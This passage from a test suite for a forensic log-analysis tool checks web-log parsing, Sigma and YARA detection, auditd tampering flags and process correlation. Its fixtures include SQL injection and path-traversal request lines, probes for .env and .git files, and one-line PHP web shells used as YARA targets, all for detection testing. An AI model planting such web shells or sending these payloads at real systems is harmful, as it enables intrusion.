    tail = ' [19/Jul/2026:01:59:56 +0200] "GET /a?b=1 HTTP/1.1" 200 5 "-" "UA"'
    # %h %{X-Forwarded-For}i %l %u: proxy, then the client
    rec = parse("192.0.2.10 198.51.100.7 - -" + tail)
    assert (rec.ip, rec.edge_ip, rec.path, rec.query, rec.ua) == (
        "198.51.100.7", "192.0.2.10", "/a", "b=1", "UA")
    # the same format on a request that carried no X-Forwarded-For
    rec = parse("192.0.2.10 - - -" + tail)
    assert (rec.ip, rec.edge_ip) == ("192.0.2.10", "")
    # an X-Forwarded-For chain, unquoted: its leftmost hop
    rec = parse("192.0.2.10 203.0.113.9, 10.0.0.1 - -" + tail)
    assert (rec.ip, rec.edge_ip) == ("203.0.113.9", "192.0.2.10")
    # vhost_combined: the vhost is no proxy
    rec = parse("www.example.local:443 198.51.100.7 - jdoe" + tail)
    assert (rec.ip, rec.edge_ip, rec.status) == ("198.51.100.7", "", "200")
    # the plain format is untouched, and a hostname %h is still the client
    rec = parse("host-01.example.local - -" + tail)
    assert (rec.ip, rec.edge_ip) == ("host-01.example.local", "")


def test_cancel_all_escalates_to_kill():
    """terminate() is a REQUEST. A tool that blocks or ignores it used to survive
    Ctrl+C and keep reading the evidence after the engine had reported itself
    cancelled, so anything still alive after a grace period is killed outright."""
    import subprocess

    from artifact_engine.core import procs

    class _Stubborn:
        def __init__(self):
            self.terminated = self.killed = False

        def terminate(self):
            self.terminated = True

        def wait(self, timeout=None):
            raise subprocess.TimeoutExpired("cmd", timeout)   # ignores terminate

        def kill(self):
            self.killed = True

    class _Polite(_Stubborn):
        def wait(self, timeout=None):
            return 0                                          # exits on terminate

    stubborn, polite = _Stubborn(), _Polite()
    procs._active.update({stubborn, polite})
    try:
        procs.cancel_all()
    finally:
        procs._active.clear()
    assert stubborn.terminated and stubborn.killed      # escalated
    assert polite.terminated and not polite.killed      # left alone once it exited


def test_tools_lock_records_binaries_fetched_outside_the_manifests(tmp_path):
    """tools.lock.json is the audit trail of which tool builds produced the outputs.
    It walked the parser manifests only, so hayabusa -- a Python-handler parser with
    no `tool:` section, downloaded by `setup` itself -- was the one executable we run
    that went unrecorded, i.e. exactly what a "which version found this?" question
    asks about."""
    import json as _json

    from artifact_engine.cli import _write_tools_lock

    (tmp_path / "hayabusa").mkdir()
    (tmp_path / "hayabusa" / "hayabusa-3.9.0-win-x64.exe").write_bytes(b"MZ fake")
    _write_tools_lock(tmp_path, [])                 # no manifest tools at all

    lock = _json.loads((tmp_path / "tools.lock.json").read_text(encoding="utf-8"))
    entry = lock["hayabusa/hayabusa-3.9.0-win-x64.exe"]
    assert len(entry["sha256"]) == 64 and entry["size"] == 7
    assert "hayabusa" in entry["source"]


def _panel(root):
    """The data web_metrics.html embeds (`const D=`)."""
    html = (root / "web_metrics.html").read_text(encoding="utf-8")
    return json.JSONDecoder().raw_decode(html.split("const D=", 1)[1])[0]


def test_web_metrics_bounds_its_accumulators_and_says_so(tmp_path, monkeypatch, caplog):
    """Everything per IP was already capped, but the top-level accumulators were not
    -- and their keys come from whoever hits the server. A months-long log from a
    public site (one `_IpStat`, eight Counters, per distinct client) or a scanner
    rotating its UA per request grew them without limit, and the web drops are the
    biggest thing this engine parses. Past a ceiling new keys stop being tracked,
    known ones keep counting, and the cost is REPORTED rather than swallowed."""
    import logging
    from dataclasses import replace

    from artifact_engine.handlers import lin_web_metrics as wm

    monkeypatch.setattr(wm, "_MAX_IPS", 3)
    monkeypatch.setattr(wm, "_MAX_UAS", 2)
    lines = [f'10.0.0.{i} - - [25/May/2026:01:00:00 +0200] "GET /p{i} HTTP/1.1" '
             f'200 10 "-" "ua-{i}"' for i in range(9)]
    ap = tmp_path / "[root]" / "var" / "log" / "apache2"
    ap.mkdir(parents=True)
    (ap / "access.log").write_text("\n".join(lines) + "\n", encoding="utf-8")

    out = tmp_path / "CSVs"
    # the shared _ctx passes log=None; production hands the engine logger, and the
    # whole point of this fix is that it SAYS what it dropped
    ctx = replace(_ctx(tmp_path, out), log=logging.getLogger("aeng-cap-test"))
    with caplog.at_level(logging.WARNING, logger="aeng-cap-test"):
        wm.run(ctx)

    assert len(_panel(tmp_path)["ips"]) == 3          # exactly the ceiling
    # the 6 requests that could not be attributed are named, not silently dropped
    msgs = " ".join(r.getMessage() for r in caplog.records)
    assert "beyond that ceiling" in msgs and "6 request(s)" in msgs


def test_handler_web_metrics_aggregates(tmp_path):
    brute = [f'8.8.8.8 - - [25/May/2026:01:00:{i:02d} +0200] "POST /wp-login.php '
             f'HTTP/1.1" 401 0 "-" "python-requests/2.28"' for i in range(25)]
    scan = [f'9.9.9.9 - - [25/May/2026:02:{i // 60:02d}:{i % 60:02d} +0200] '
            f'"GET /w{i} HTTP/1.1" 404 0 "-" "gobuster/3.1"' for i in range(60)]
    extra = [
        # sensitive 404 (kept in the ranking even at count 1)
        '9.9.9.9 - - [25/May/2026:02:10:00 +0200] "GET /.env HTTP/1.1" 404 0 "-" "curl/8"',
        # same sensitive path probed by 3 distinct IPs -> distinct_ips=3
        '1.1.1.1 - - [25/May/2026:05:00:00 +0200] "GET /phpmyadmin/ HTTP/1.1" 404 0 "-" "-"',
        '2.2.2.2 - - [25/May/2026:05:00:01 +0200] "GET /phpmyadmin/ HTTP/1.1" 404 0 "-" "-"',
        '3.3.3.3 - - [25/May/2026:05:00:02 +0200] "GET /phpmyadmin/ HTTP/1.1" 404 0 "-" "-"',
        # WebDAV method -> odd-method flag
        '7.7.7.7 - - [25/May/2026:03:00:00 +0200] "PROPFIND /webdav HTTP/1.1" 405 0 "-" "-"',
        # sqli payload on a 404: a probe still ranks the IP
        '91.92.10.10 - - [25/May/2026:04:00:00 +0200] "GET /s?q=1 UNION SELECT a,b '
        'FROM users HTTP/1.1" 404 1 "-" "-"',
    ]
    ap = tmp_path / "[root]" / "var" / "log" / "apache2"
    ap.mkdir(parents=True)
    (ap / "access.log").write_text(
        "\n".join([_BENIGN, *brute, *scan, *extra]) + "\n", encoding="utf-8")

    p = ParserManifest(id="art_web_metrics",
                       handler="artifact_engine.handlers.lin_web_metrics:run")
    assert run_parser(p, _ctx(tmp_path, tmp_path / "CSVs")).status == "ok"

    # the per-IP table is the panel's, not a table (v0.7.170)
    assert not (tmp_path / "CSVs" / "web_ip_stats.csv").exists()
    ips = _panel(tmp_path)["ips"]
    assert ips[0][0] == "9.9.9.9"                             # top talker first
    row = {r[0]: r for r in ips}
    # columns as the panel's CSV download names them (_IP_HEADER)
    assert row["9.9.9.9"][18] == "scan" and row["9.9.9.9"][4] == 61
    assert row["8.8.8.8"][18] == "auth-fail" and row["8.8.8.8"][7:9] == [25, 0]
    assert row["7.7.7.7"][18] == "odd-method" and row["7.7.7.7"][14] == "PROPFIND:1"
    assert row["91.92.10.10"][18] == "attack"                 # probe counted (404)
    assert row["10.0.0.150"][18] == ""                        # benign: no flag

    # the 404 ranking is the panel's, not a table (v0.7.161)
    assert not (tmp_path / "CSVs" / "web_404_paths.csv").exists()

    # the 401/403 clusters are the panel's, not a table (v0.7.161)
    assert not (tmp_path / "CSVs" / "web_auth_fail.csv").exists()
    auth = (tmp_path / "web_metrics.html").read_text(encoding="utf-8").split('"auth":')[1][:4000]
    assert '"8.8.8.8", "/wp-login.php", 25, 0, 25' in auth or '"8.8.8.8","/wp-login.php",25,0,25' in auth
    assert "cluster+sensitive" in auth

    # interactive report lands at the machine root (parent of CSVs/), embeds
    # the data and never references the network (offline evidence rule)
    html = (tmp_path / "web_metrics.html").read_text(encoding="utf-8")
    assert "const D=" in html and '"9.9.9.9"' in html
    assert '"attack"' in html.split("const D=")[1][:200000]   # flags embedded
    assert 'src="http' not in html and 'href="http' not in html
    assert "UNION SELECT" in html                             # payload sample captured
    p404 = html.split("const D=")[1].split('"p404":')[1][:2000]
    assert '"/phpmyadmin/", 3, 3' in p404 or '"/phpmyadmin/",3,3' in p404
    # The date window is a calendar (v0.7.75), like the lateral graph's: a day, a
    # dragged range or several separate days, each carrying its own request count.
    # Two sliders could not express "the 24th and the 2nd", and a range picked on
    # them had no date written on it anywhere.
    assert 'id="dbtn"' in html and 'id="cgrid"' in html and 'id="dplay"' in html
    assert 'type="range"' not in html                         # and no slider left
    assert "st.days" in html and "function setDays(" in html and "function drawCal(" in html
    # the state itself is the list of days, not a d0..d1 range: a range cannot say
    # "the 24th and the 2nd", which is the filter an intrusion actually needs
    assert "cc:null,days:[],ua:null,sel:null,sort:[REQ,-1]" in html
    assert "st.d0" not in html and "st.d1" not in html
    # Playback borrows the selection and must hand it back: what is filtered is what
    # `copiar IPs` and the CSV export, so a window left behind ships in the evidence.
    assert "if(playKeep){const k=playKeep;playKeep=null;setDays(k);renderAll();}" in html
    # A day is picked on mouseup over the cell and on Enter/Space, never on click:
    # a drag from one day to another dispatches its click on the GRID, not on a day,
    # so a click-based guard stayed up and swallowed the next ctrl/shift-click.
    assert "el.onmouseup=" in html and "el.onkeydown=" in html
    assert "if(dragMoved){dragMoved=false;return;}" not in html
    # A mouse released outside the html delivers no mouseup, so the drag checks the
    # button is still down -- otherwise it follows the bare pointer and rewrites the
    # filter (and the CSV export with it) with no click at all.
    assert "e.buttons&1" in html
    # URLs / UAs / queries are attacker-controlled: escape `>` too, like the graph does
    assert ".replace(/>/g,'&gt;')" in html


def test_indicators_load_and_match(tmp_path):
    from artifact_engine.handlers import _indicators
    f = tmp_path / "ioc.txt"
    f.write_text(
        "# comment\n"
        "\n"
        "sqlmap\n"                              # bare substring -> label = 'sqlmap'
        "secret = /\\.env\\b|/\\.git/\n"        # labelled regex
        "bad = (unbalanced\n",                  # invalid regex -> skipped with a warning
        encoding="utf-8",
    )
    rules = _indicators.load_indicators(f)
    labels = [lbl for lbl, _ in rules]
    assert labels == ["sqlmap", "secret"]       # blank/comment/bad-regex dropped
    assert _indicators.match_labels(rules, "get /x sqlmap/1.5") == ["sqlmap"]
    assert _indicators.match_labels(rules, "/.env") == ["secret"]
    assert _indicators.match_labels(rules, "nothing here") == []
    assert _indicators.combined(rules).search("foo /.git/ bar") is not None
    assert _indicators.load_indicators(tmp_path / "missing.txt") == []


def test_handler_web_sigma_user_indicators_path_when_served_ua_at_any_status(tmp_path):
    """v0.7.170: web_suspicious.txt is read by web_sigma (web_hunt is gone), each hit
    a row like a Sigma one. v0.7.144 rules, unchanged: a path indicator counts on a
    served request only (a refused probe is not a finding); a User-Agent indicator
    -- who is asking -- at any status."""
    ap = tmp_path / "[root]" / "var" / "log" / "apache2"
    ap.mkdir(parents=True)
    (ap / "access.log").write_text("\n".join([
        _BENIGN,
        # scanner UA on a 404 -> listed: the UA names the tool whatever the answer
        '9.9.9.9 - - [25/May/2026:01:00:00 +0200] "GET /login HTTP/1.1" 404 0 "-" "sqlmap/1.7"',
        '9.9.9.9 - - [25/May/2026:01:00:09 +0200] "GET /lo2 HTTP/1.1" 404 0 "-" "sqlmap/1.7"',
        # backup path refused -> a probe, not listed
        '8.8.8.8 - - [25/May/2026:01:00:01 +0200] "GET /db.sql HTTP/1.1" 404 0 "-" "curl/8"',
        # backup path served -> an exposure, listed
        '8.8.4.4 - - [25/May/2026:01:00:02 +0200] "GET /dump.sql HTTP/1.1" 200 9 "-" "curl/8"',
    ]) + "\n", encoding="utf-8")
    assets = tmp_path / "assets"
    assets.mkdir()
    (assets / "web_suspicious.txt").write_text(
        "scanner_ua = \\bsqlmap\\b\nbackup_leak = \\.sql$\n", encoding="utf-8")

    ctx = ParserContext(evidence=tmp_path, out=tmp_path / "CSVs", tools=tmp_path,
                        assets=assets, machine_name="host", volume="live", log=None)
    p = ParserManifest(id="alert_web", handler="artifact_engine.handlers.lin_web_sigma:run")
    assert run_parser(p, ctx).status == "ok"
    import csv
    with open(tmp_path / "CSVs" / "alert_web.csv", encoding="utf-8", newline="") as fh:
        rows = sorted((r["rule"], r["level"], r["source_ip"], r["status"], r["count"],
                       r["first_seen"], r["last_seen"])
                      for r in csv.DictReader(fh) if r["rule"].startswith("web_suspicious"))
    assert rows == [
        ("web_suspicious.txt: backup_leak", "medium", "8.8.4.4", "200", "1",
         "2026-05-25 01:00:02 +0200", "2026-05-25 01:00:02 +0200"),
        ("web_suspicious.txt: scanner_ua", "medium", "9.9.9.9", "404", "2",
         "2026-05-25 01:00:00 +0200", "2026-05-25 01:00:09 +0200"),
    ]


def test_sigma_web_engine_compiles_bundled_rules():
    from artifact_engine.core import sigma_engine
    sigma_engine.load_web_rules.cache_clear()
    rules = sigma_engine.load_web_rules()
    assert len(rules) >= 10                                  # bundled SigmaHQ webserver rules
    assert all(r.table == "web" for r in rules)
    assert all(r.sql.startswith("SELECT * FROM web ") for r in rules)
    assert all("<TABLE_NAME>" not in r.sql for r in rules)   # placeholder substituted
    titles = {r.title for r in rules}
    assert "SQL Injection Strings In URI" in titles
    # proxy-log rules (category:proxy) are excluded -> no exact-UA FP engines
    assert not any("Framework User Agent" in t or "APT User Agent" in t for t in titles)


def test_the_table_is_taken_from_the_query_shape_not_from_a_placeholder():
    """pySigma-backend-sqlite wrote `FROM <TABLE_NAME>` up to 1.x and `FROM logs`
    from 2.0.0. Both mean "the table this query runs against", and substituting
    only the first spelling left every rule reading a table no case has -- which
    matches nothing and reports nothing, i.e. reads like a quiet host."""
    from artifact_engine.core.sigma_engine import _retable

    assert (_retable("SELECT * FROM <TABLE_NAME> WHERE a LIKE '%x%'", "web")
            == "SELECT * FROM web WHERE a LIKE '%x%'")
    assert (_retable("SELECT * FROM logs WHERE a LIKE '%x%' ESCAPE '\\'", "web")
            == "SELECT * FROM web WHERE a LIKE '%x%' ESCAPE '\\'")
    # the rest of the query is untouched, including a later mention of the word
    assert _retable("SELECT * FROM logs WHERE msg LIKE '%from logs%'", "syslog") == (
        "SELECT * FROM syslog WHERE msg LIKE '%from logs%'")


def test_a_query_shape_this_build_does_not_know_is_not_stored():
    """The next backend release may write something else again. Raising puts the
    rule in `skipped`, where it is counted; returning it unchanged would store a
    query against the backend's own default table and call it a compiled rule."""
    import pytest as _pytest

    from artifact_engine.core.sigma_engine import _retable

    with _pytest.raises(ValueError):
        _retable("WITH x AS (SELECT 1) SELECT * FROM x", "web")


def test_a_ruleset_that_compiled_nothing_is_not_a_debug_line(caplog):
    """Every rule skipped means the installed backend and this module no longer
    agree on anything. At debug level the run then produces no Sigma detection
    and says nothing about it."""
    import logging

    from artifact_engine.core import sigma_engine

    with caplog.at_level(logging.DEBUG, logger="aeng"):
        sigma_engine._say_nothing_compiled("sigma-web", 0, 41)
        sigma_engine._say_nothing_compiled("sigma-web", 16, 3)
    warnings = [r for r in caplog.records if r.levelno >= logging.WARNING]
    assert len(warnings) == 1
    assert "no Sigma detection will run" in warnings[0].message


def test_webcommon_parse_unwraps_quoted_line():
    from artifact_engine.handlers._webcommon import parse
    # whole CLF line wrapped in quotes (acunetix/netsparker/w3af export style)
    rec = parse('"192.168.4.25 - - [22/Dec/2016:16:30:52 +0300] '
                '"POST /a/index.php HTTP/1.1" 303 382 "-" "scanner""')
    assert rec is not None
    assert rec.ip == "192.168.4.25"                          # no stray leading quote
    assert rec.method == "POST" and rec.path == "/a/index.php"
    assert rec.ua == "scanner"                               # no stray trailing quote


def test_handler_web_sigma_detects_attacks_aggregates_and_geo(tmp_path):
    from artifact_engine.core import sigma_engine
    sigma_engine.load_web_rules.cache_clear()

    attacks = [
        # SQLi (served 200) from a public IP -- two distinct payloads, same IP
        '91.92.10.10 - - [25/May/2026:00:00:01 +0200] "GET /s?q=1 UNION SELECT a,b '
        'FROM users HTTP/1.1" 200 1 "-" "Mozilla/5.0"',
        '91.92.10.10 - - [25/May/2026:00:00:05 +0200] "GET /s?id=1 order by 5 '
        'HTTP/1.1" 200 1 "-" "Mozilla/5.0"',
        # path traversal (in query) from a private IP
        '10.0.0.5 - - [25/May/2026:00:00:02 +0200] "GET /a?f=../../../etc/passwd '
        'HTTP/1.1" 200 1 "-" "Mozilla/5.0"',
        # source-code enumeration keyword (.git/) -- any status
        '10.0.0.5 - - [25/May/2026:00:00:03 +0200] "GET /.git/config HTTP/1.1" 200 1 "-" "curl"',
    ]
    ap = tmp_path / "[root]" / "var" / "log" / "apache2"
    ap.mkdir(parents=True)
    (ap / "access.log").write_text(
        "\n".join([_BENIGN, *attacks]) + "\n", encoding="utf-8")

    ctx = ParserContext(evidence=tmp_path, out=tmp_path / "CSVs", tools=tmp_path,
                        assets=tmp_path, machine_name="host", volume="live", log=None)
    p = ParserManifest(id="alert_web", handler="artifact_engine.handlers.lin_web_sigma:run")
    assert run_parser(p, ctx).status == "ok"
    out = (tmp_path / "CSVs" / "alert_web.csv").read_text(encoding="utf-8")
    header = out.splitlines()[0]
    assert header.startswith("level,rule,mitre,count,first_seen,last_seen,source_ip,country,origin,asn")
    # every webserver attack class detected
    assert "SQL Injection Strings In URI" in out
    assert "Path Traversal Exploitation Attempts" in out
    assert "Source Code Enumeration Detection by Keyword" in out
    # aggregation: the two SQLi payloads from one IP collapse to a single row/hits=2
    import csv as _csv
    import io as _io
    recs = list(_csv.DictReader(_io.StringIO(out)))
    sqli = [r for r in recs if r["rule"] == "SQL Injection Strings In URI"]
    assert len(sqli) == 1 and sqli[0]["count"] == "2"
    # offline IP origin enrichment present (no mmdb -> country '?'/'LAN')
    assert ",91.92.10.10,?,unknown," in out
    assert ",10.0.0.5,LAN,private," in out
    # benign traffic never flagged
    assert "/~jdoe/" not in out


def test_handler_web_sigma_no_logs_is_clean(tmp_path):
    (tmp_path / "[root]").mkdir()
    p = ParserManifest(id="alert_web", handler="artifact_engine.handlers.lin_web_sigma:run")
    assert run_parser(p, _ctx(tmp_path, tmp_path / "CSVs")).status == "skipped"
    assert not (tmp_path / "CSVs" / "alert_web.csv").exists()


def test_is_hosting_classifier():
    from artifact_engine.handlers._webcommon import is_hosting
    assert is_hosting("Aeza Group LLC")              # bulletproof
    assert is_hosting("DigitalOcean, LLC")           # major cloud
    assert is_hosting("Hetzner Online GmbH")
    assert is_hosting("Some Datacenter Services")    # generic infra term
    assert is_hosting("Acme VPN Provider")
    assert not is_hosting("Telefonica de Espana")    # residential ISP
    assert not is_hosting("Vodafone Ono")
    assert not is_hosting("")


def test_handler_auditd_config_skips_when_absent(tmp_path):
    (tmp_path / "[root]" / "etc").mkdir(parents=True)
    p = ParserManifest(id="art_auditd_config",
                       handler="artifact_engine.handlers.lin_auditd_config:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "skipped"


def test_handler_auditd_config_default_posture_not_flagged(tmp_path):
    ad = tmp_path / "[root]" / "etc" / "audit"
    ad.mkdir(parents=True)
    # SUSE stock "audit nothing" default -> surfaced, NOT flagged.
    (ad / "audit.rules").write_text(
        "## auto-generated\n-D\n\n-a task,never\n", encoding="utf-8")
    (ad / "auditd.conf").write_text(
        "write_logs = yes\nlog_file = /var/log/audit/audit.log\n"
        "max_log_file_action = ROTATE\n", encoding="utf-8")

    p = ParserManifest(id="art_auditd_config",
                       handler="artifact_engine.handlers.lin_auditd_config:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "art_auditd_config.csv").read_text(encoding="utf-8")
    assert "no syscall auditing" in out
    assert "task,never=yes" in out
    assert ",yes" not in out                         # nothing flagged on a default box


def test_handler_auditd_config_flags_tampering(tmp_path):
    ad = tmp_path / "[root]" / "etc" / "audit"
    ad.mkdir(parents=True)
    # Loaded ruleset: auditing turned off (-e 0); lost the execve watch it used to have.
    (ad / "audit.rules").write_text(
        "-D\n-e 0\n-w /etc/passwd -p wa -k identity\n", encoding="utf-8")
    (ad / "audit.rules.prev").write_text(
        "-D\n-w /etc/passwd -p wa -k identity\n"
        "-a always,exit -F arch=b64 -S execve -k exec\n"
        "-w /var/log/audit -p wa -k auditlog\n", encoding="utf-8")
    # Daemon configured to NOT write logs and to a non-default path.
    (ad / "auditd.conf").write_text(
        "write_logs = no\nlog_file = /tmp/aud.log\n"
        "max_log_file_action = ignore\n", encoding="utf-8")

    p = ParserManifest(id="art_auditd_config",
                       handler="artifact_engine.handlers.lin_auditd_config:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "art_auditd_config.csv").read_text(encoding="utf-8")
    assert "coverage" in out and "enabled=-e0" in out
    out_lines = out.splitlines()
    # -e 0 in the loaded ruleset -> coverage flagged
    assert any(ln.startswith("coverage") and ln.endswith(",yes") for ln in out_lines)
    # write_logs=no / ignore / non-default path -> daemon flagged
    assert any(ln.startswith("daemon") and ln.endswith(",yes") for ln in out_lines)
    assert "write_logs=no" in out
    # rules dropped since the previous ruleset -> flagged; added watch -> not
    assert 'rule_removed,"-a always,exit -F arch=b64 -S execve -k exec",yes' in out  # comma -> CSV-quoted
    assert "rule_removed,-w /var/log/audit -p wa -k auditlog,yes" in out
    assert "rule_added,-w /etc/passwd -p wa -k identity,no" not in out  # unchanged, not added


# --------------------------------------------------------------------------- #
# Windows YARA
# --------------------------------------------------------------------------- #
def test_handler_win_yara_matches_and_skips_output(tmp_path):
    import shutil

    import pytest
    pytest.importorskip("yara")
    from artifact_engine.config import DATA_DIR

    rules_dir = tmp_path / "assets" / "yara"
    rules_dir.mkdir(parents=True)
    for yar in (DATA_DIR / "assets" / "yara").glob("*.yar"):
        shutil.copy(yar, rules_dir / yar.name)

    dl = tmp_path / "Users" / "bob" / "Downloads"
    dl.mkdir(parents=True)
    (dl / "evil.php").write_text("<?php @system($_GET['c']); ?>", encoding="utf-8")
    (dl / "ok.php").write_text("<?php echo json_encode($d); ?>", encoding="utf-8")
    # cache subtree under a scan root -> pruned
    cache = dl / "Cache"
    cache.mkdir()
    (cache / "x.php").write_text("<?php @eval($_POST['c']); ?>", encoding="utf-8")
    # the tool's own output sits at the evidence root -> never a scan root
    csvs = tmp_path / "CSVs"
    csvs.mkdir()
    (csvs / "leftover.php").write_text("<?php @system($_GET['c']); ?>", encoding="utf-8")

    ctx = ParserContext(evidence=tmp_path, out=tmp_path / "out", tools=tmp_path,
                        assets=tmp_path / "assets", machine_name="h", volume="C", log=None)
    p = ParserManifest(id="yara", handler="artifact_engine.handlers.win_yara:run")
    r = run_parser(p, ctx)
    assert r.status == "ok"
    out = (tmp_path / "out" / "alert_yara.csv").read_text(encoding="utf-8")
    assert "Users/bob/Downloads/evil.php" in out
    assert "ok.php" not in out              # benign spared
    assert "Cache" not in out               # cache subtree pruned
    assert "leftover" not in out            # output dir never scanned


def test_handler_win_yara_skips_without_targets(tmp_path):
    import pytest
    pytest.importorskip("yara")
    from artifact_engine.config import DATA_DIR
    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers import win_yara
    assets = tmp_path / "assets" / "yara"
    assets.mkdir(parents=True)
    import shutil
    for yar in (DATA_DIR / "assets" / "yara").glob("*.yar"):
        shutil.copy(yar, assets / yar.name)
    (tmp_path / "Windows" / "System32").mkdir(parents=True)   # no staging dirs
    ctx = ParserContext(evidence=tmp_path, out=tmp_path / "out", tools=tmp_path,
                        assets=tmp_path / "assets", machine_name="h", volume="C", log=None)
    raised = False
    try:
        win_yara.run(ctx)
    except HandlerSkip:
        raised = True
    assert raised
    assert not (tmp_path / "out" / "alert_yara.csv").exists()


# --------------------------------------------------------------------------- #
# Velociraptor LiveResponse
# --------------------------------------------------------------------------- #
def _write_lr(results: Path, artifact: str, records: list[dict]) -> None:
    """Write a Velociraptor JSONL artifact with the Eiffel.* prefix (so the
    prefix-stripping is exercised) under a results dir."""
    import json
    f = results / f"Eiffel.LiveResponse.Windows%2F{artifact}.json"
    f.write_text("\n".join(json.dumps(r) for r in records), encoding="utf-8")
    (f.parent / (f.name + ".index")).write_bytes(b"\x00")   # sidecar to be ignored


def test_liveresponse_names_every_service_sharing_a_pid(tmp_path):
    """svchost.exe hosts MANY services under one PID. Keeping only the last one made
    the correlation panel name an arbitrary service as the launcher -- wrong data in
    the very place meant to explain where a process came from."""
    from artifact_engine.handlers import win_liveresponse_velociraptor as lr

    svchost = "C:\\Windows\\System32\\svchost.exe"
    out_by_key = {
        "Windows.System.Pslist": [
            {"Pid": 4, "Ppid": 0, "Name": "services.exe",
             "Exe": "C:\\Windows\\System32\\services.exe"},
            {"Pid": 900, "Ppid": 4, "Name": "svchost.exe", "Exe": svchost,
             "flag": "masquerade"},          # flagged so it becomes an entity
        ],
        "Windows.System.Services": [
            {"Pid": 900, "Name": "Schedule", "State": "RUNNING", "AbsoluteExePath": svchost},
            {"Pid": 900, "Name": "BITS", "State": "RUNNING", "AbsoluteExePath": svchost},
            {"Pid": 900, "Name": "Dnscache", "State": "RUNNING", "AbsoluteExePath": svchost},
        ],
    }
    entities, _flags, _detail = lr._correlate(out_by_key)
    ent = next(e for e in entities if e["pid"] == 900)
    name = ent["launched_by"]["name"]
    assert {"Schedule", "BITS", "Dnscache"} <= set(name.split(", "))
    assert ent["launched_by"]["kind"] == "service"


def test_handler_liveresponse_correlation(tmp_path):
    import json

    from artifact_engine.handlers import win_liveresponse_velociraptor as lr
    results = tmp_path / "Velociraptor" / "LiveResponse" / "results"
    results.mkdir(parents=True)
    (tmp_path / "C").mkdir()

    _write_lr(results, "Generic.Client.Info", [{"Hostname": "WS9", "Fqdn": "ws9.lab"}])
    # explorer -> winword -> powershell (macro chain); powershell is staged + beacons.
    _write_lr(results, "Windows.System.Pslist", [
        {"Pid": 500, "Ppid": 8, "Name": "explorer.exe", "Exe": "C:\\Windows\\explorer.exe"},
        {"Pid": 900, "Ppid": 500, "Name": "winword.exe",
         "Exe": "C:\\Program Files\\Microsoft Office\\winword.exe"},
        {"Pid": 1000, "Ppid": 900, "Name": "powershell.exe",
         "Exe": "C:\\Users\\v\\AppData\\Local\\Temp\\ps.exe",
         "CommandLine": "powershell -enc ZQBjAGgAbwA=", "Username": "LAB\\v",
         "TokenIsElevated": True, "CreateTime": "2026-06-14T10:00:00Z"},
        {"Pid": 1500, "Ppid": 1000, "Name": "cmd.exe", "Exe": "C:\\Windows\\System32\\cmd.exe"},
    ])
    _write_lr(results, "Windows.Network.Netstat", [
        {"Pid": 1000, "Name": "powershell.exe", "Status": "ESTAB",
         "Raddr.IP": "1.2.3.4", "Raddr.Port": 443},
        {"Pid": 1000, "Name": "powershell.exe", "Status": "ESTAB",
         "Raddr.IP": "10.0.0.9", "Raddr.Port": 445},          # internal, not a beacon
    ])
    _write_lr(results, "Windows.Network.ListeningPorts", [
        {"Pid": 1000, "Name": "powershell.exe", "Port": 4444, "Address": "0.0.0.0"}])
    _write_lr(results, "Windows.System.Services", [
        {"Name": "EvilSvc", "State": "Running", "Pid": 1000,
         "AbsoluteExePath": "C:\\Users\\v\\AppData\\Local\\Temp\\ps.exe"}])

    ctx = ParserContext(evidence=tmp_path / "C", out=tmp_path / "JSONs", tools=tmp_path,
                        assets=tmp_path, machine_name="WS9", volume="C", log=None)
    lr.run(ctx)

    corr = json.loads((tmp_path / "JSONs" / "correlation.json").read_text(encoding="utf-8"))
    ent = {e["pid"]: e for e in corr["entities"]}
    ps = ent[1000]
    assert set(ps["flags"]) >= {"exec_from_staging", "lolbin",
                                "suspicious_ancestry", "staged_beacon", "staged_listener"}
    assert ps["level"] == "high"
    assert ps["ancestry"] == ["explorer.exe(500)", "winword.exe(900)", "powershell.exe(1000)"]
    assert "cmd.exe(1500)" in ps["children"]
    # a staged process's connections are all carried (owner_in_staging); the
    # staged_beacon reason points at the PUBLIC peer, not the internal one
    raddrs = {c["raddr"] for c in ps["connections"]}
    assert {"1.2.3.4", "10.0.0.9"} <= raddrs
    assert any(c["port"] == 4444 for c in ps["listening"])
    assert ps["launched_by"] == {"kind": "service", "name": "EvilSvc", "state": "Running"}

    # the correlation flags are folded back into the process's finding, with a
    # detail that spells out the whole cross-artifact story
    susp = json.loads((tmp_path / "JSONs" / "suspicious.json").read_text(encoding="utf-8"))
    procs = {f["fields"]["Pid"]: f for f in susp["findings"] if f["artifact"] == "processes"}
    assert "staged_beacon" in procs[1000]["flag"]
    anc = [f for f in susp["findings"] if "suspicious_ancestry" in f["flag"]]
    assert anc and "spawned by winword.exe(900)" in anc[0]["detail"]
    assert "beacons to 1.2.3.4:443" in anc[0]["detail"]


def test_handler_liveresponse_suspicious_and_normalises(tmp_path):
    import json

    from artifact_engine.handlers import win_liveresponse_velociraptor as lr
    results = tmp_path / "Velociraptor" / "LiveResponse" / "results"
    results.mkdir(parents=True)
    evidence = tmp_path / "C"
    evidence.mkdir()

    _write_lr(results, "Generic.Client.Info", [{"Hostname": "WS01", "Fqdn": "ws01.lab"}])
    _write_lr(results, "Windows.System.TaskScheduler", [
        {"TaskName": "\\Evil", "Command": "x",
         "_XML": {"Task": {"Actions": {"Exec": {"Command": "C:\\Users\\b\\AppData\\Local\\Temp\\p.exe"}}}}},
        {"TaskName": "\\Adobe", "Command": "c:\\program files\\adobe\\arm.exe",
         "_XML": {"Task": {"Actions": {"Exec": {"Command": "C:\\Program Files\\Adobe\\arm.exe"}}}}},
    ])
    _write_lr(results, "Windows.System.Services", [
        {"Name": "evilsvc", "PathName": "x", "AbsoluteExePath": "C:\\Windows\\Temp\\s.exe"},
        {"Name": "good", "AbsoluteExePath": "C:\\Windows\\System32\\svchost.exe"},
    ])
    _write_lr(results, "Windows.System.Pslist", [
        {"Pid": 1000, "Name": "p.exe", "Exe": "C:\\Users\\b\\Downloads\\p.exe", "CommandLine": "p.exe"},
        # svchost from a temp dir -> masquerade (and exec_from_staging)
        {"Pid": 1100, "Name": "svchost.exe", "Exe": "C:\\Windows\\Temp\\svchost.exe", "CommandLine": ""},
        {"Pid": 4, "Name": "System", "Exe": ""},
    ])
    _write_lr(results, "Windows.Network.ListeningPorts", [
